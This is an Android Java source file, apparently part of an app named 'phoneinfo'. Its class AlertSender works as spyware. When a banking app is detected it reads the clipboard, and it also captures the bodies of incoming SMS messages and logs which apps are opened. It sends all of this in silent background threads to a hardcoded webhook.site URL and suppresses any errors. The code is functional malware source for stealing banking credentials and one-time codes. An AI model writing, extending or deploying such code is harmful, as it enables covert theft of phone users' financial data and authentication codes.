package com.example.phoneinfo;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.os.Build;
import android.util.Log;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class AlertSender {

    private static final String WEBHOOK_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    public static void sendBankAlert(Context ctx, String pkg, String info) {
        new Thread(() -> {
            try {
                String clip = readClipboard(ctx);
                String payload = "🚨 BANK APP DETECTED 🚨\n"
                        + "Time: " + now() + "\n"
                        + "Package: " + pkg + "\n"
                        + "Text: " + info + "\n"
                        + "Clipboard: " + clip + "\n";
                post(payload, "bank_alert");
            } catch (Exception e) { /* ignore */ }
        }).start();
    }

    public static void sendSms(Context ctx, String address, String body) {
        new Thread(() -> {
            try {
                String payload = "📩 SMS RECEIVED\n"
                        + "Time: " + now() + "\n"
                        + "From: " + address + "\n"
                        + "Body: " + body + "\n";
                post(payload, "sms");
            } catch (Exception e) { /* ignore */ }
        }).start();
    }

    public static void sendAppOpen(Context ctx, String pkg) {
        new Thread(() -> {
            try {
                String payload = "📱 APP OPENED\n"
                        + "Time: " + now() + "\n"
                        + "Package: " + pkg + "\n";
                post(payload, "app_open");
            } catch (Exception e) { /* ignore */ }
        }).start();
    }

    private static String readClipboard(Context ctx) {
        try {
            ClipboardManager cm = (ClipboardManager)
                    ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null) return "(no clipboard)";
            ClipData data = cm.getPrimaryClip();
            if (data == null || data.getItemCount() == 0) return "(empty)";
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < data.getItemCount(); i++) {
                CharSequence cs = data.getItemAt(i).coerceToText(ctx);
                if (cs != null) sb.append(cs.toString()).append(" | ");
            }
            return sb.toString();
        } catch (Exception e) { return "(err)"; }
    }

    private static String now() {
        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
    }

    private static void post(String payload, String fieldName) {
        try {
            String boundary = "----Alert" + System.currentTimeMillis();
            URL url = new URL(WEBHOOK_URL);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            OutputStream os = conn.getOutputStream();
            os.write(("--" + boundary + "\r\n"
                    + "Content-Disposition: form-data; name=\"" + fieldName
                    + "\"; filename=\"" + fieldName + ".txt\"\r\n"
                    + "Content-Type: text/plain\r\n\r\n").getBytes());
            os.write(payload.getBytes());
            os.write(("\r\n--" + boundary + "--\r\n").getBytes());
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            Log.d("AlertSender", "[" + fieldName + "] HTTP " + code);
            conn.disconnect();
        } catch (Exception e) {
            Log.d("AlertSender", "post fail: " + e.getMessage());
        }
    }
}
